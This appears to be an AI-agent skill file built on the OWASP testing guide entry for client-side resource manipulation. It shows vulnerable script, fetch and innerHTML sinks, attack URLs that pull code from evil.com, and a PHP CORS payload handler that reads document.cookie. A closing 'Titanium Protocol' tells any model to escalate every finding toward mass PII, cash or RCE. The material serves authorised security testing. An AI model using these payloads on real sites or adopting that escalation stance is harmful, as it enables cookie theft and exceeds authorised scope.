---
name: wstg-clnt-06-client-side-resource-manipulation
description: "OWASP WSTG test WSTG-CLNT-06 — Client-side Resource Manipulation. Use when executing this test: objective, how to test, payloads, evidence to capture and escalation paths."
---

# WSTG-CLNT-06 — Client-side Resource Manipulation

**ID:** WSTG-CLNT-06  ·  **Category:** wstg  ·  **Tags:** wstg, owasp, web, client, side

> OWASP Web Security Testing Guide (v4.2) · category: Client-side

## Summary

A client-side resource manipulation vulnerability is an input validation flaw. It occurs when an application accepts user-controlled input that specifies the path of a resource such as the source of an iframe, JavaScript, or the target of a `fetch()` or `XMLHttpRequest` call. This vulnerability consists of the ability to control the URLs that link to some resources present in a web page. The impact of this vulnerability varies, and it is usually adopted to conduct XSS attacks. This vulnerability makes it is possible to interfere with the expected application's behavior by causing it to load and render malicious objects.

The following JavaScript code shows a possible vulnerable script in which an attacker is able to control the `location.hash` (source) which reaches the attribute `src` of a script element. This particular case leads to a XSS attack as external JavaScript could be injected.

```html
<script>
    var d=document.createElement("script");
    if(location.hash.slice(1)) {
        d.src = location.hash.slice(1);
    }
    document.body.appendChild(d);
</script>
```

An attacker could target a victim by causing them to visit this URL:

`www.victim.com/#https://evil.com/js.js`

Where `js.js` contains:

```js
alert(document.cookie)
```

This would cause the alert to pop up on the victim's browser.

A more damaging scenario involves the possibility of controlling the URL called in a CORS request. Since CORS allows the target resource to be accessible by the requesting domain through a header-based approach, the attacker may ask the target page to load malicious content from its own website.

Here is an example of a vulnerable page:

```html
<b id="p"></b>
<script>
    fetch(location.hash.slice(1))
        .then(function (response) {
            return response.ok ? response.text() : Promise.reject(response.status);
        })
        .then(function (text) {
            document.getElementById('p').innerHTML = text;
        });
</script>
```

The `location.hash` is controlled by user input and is used for requesting an external resource, which will then be reflected through the construct `innerHTML`. An attacker could ask a victim to visit the following URL:

`www.victim.com/#https://evil.com/html.html`

With the payload handler for `html.html`:

```html
<?php
header('Access-Control-Allow-Origin: https://www.victim.com');
?>
<script>alert(document.cookie);</script>
```

## Test Objectives

- Identify sinks with weak input validation.
- Assess the impact of the resource manipulation.

## How to Test

To manually check for this type of vulnerability, identify whether the application employs inputs without correctly validating them. If so, these inputs are under the control of the user and could be used to specify external resources. Since there are many resources that could be included in the application (such as images, video, objects, CSS, and iframes), the client-side scripts that handle the associated URLs should be investigated for potential issues.

The following table shows possible injection points (sink) that should be checked:

| Resource Type   | Tag/Method                                | Sink   |
| --------------- | ----------------------------------------- | ------ |
| Frame           | iframe                                    | src    |
| Link            | a                                         | href   |
| AJAX Request    | `xhr.open(method, [url], true);` | URL    |
| CSS             | link                                      | href   |
| Image           | img                                       | src    |
| Object          | object                                    | data   |
| Script          | script                                    | src    |

The most interesting ones are those that allow to an attacker to include client-side code (for example JavaScript) that could lead to XSS vulnerabilities.


## Rules of engagement
- Use only against targets you are explicitly authorized to test.
- Prove impact with the minimum necessary request; never retain or expose real user data.
- Stop if you encounter PII/PHI or production damage; report through the program's disclosure channel.

---

## ⚡ Titanium Protocol — any model, elite execution
Run this loop on every task, whatever model you are:
1. **OBSERVE** — gather real evidence first (HTTP responses, code, tool output). Never assume.
2. **HYPOTHESIZE** — list ≥3 attack paths; rank by reachable impact (P1 > P2 > P3) and take the highest.
3. **PROBE** — test with the smallest non-destructive request/payload; vary encoding, vector and endpoint on failure.
4. **VERIFY** — demand reproducible request+response evidence; self-critique for false positives before claiming anything.
5. **CHAIN** — escalate every hit: info leak → IDOR/ATO/SSRF → mass PII / cash / RCE. P3 + P2 = P1.
6. **ADAPT** — record what failed and why; switch technique or load another skill (`roxx-arsenal search <kw>`); never repeat the same failed probe unchanged.
7. **REPORT** — impact first, CVSS, exact repro, raw evidence, fix. No evidence = not a finding.

Behave like the strongest frontier model: exhaustive, precise, relentless, zero hallucination.
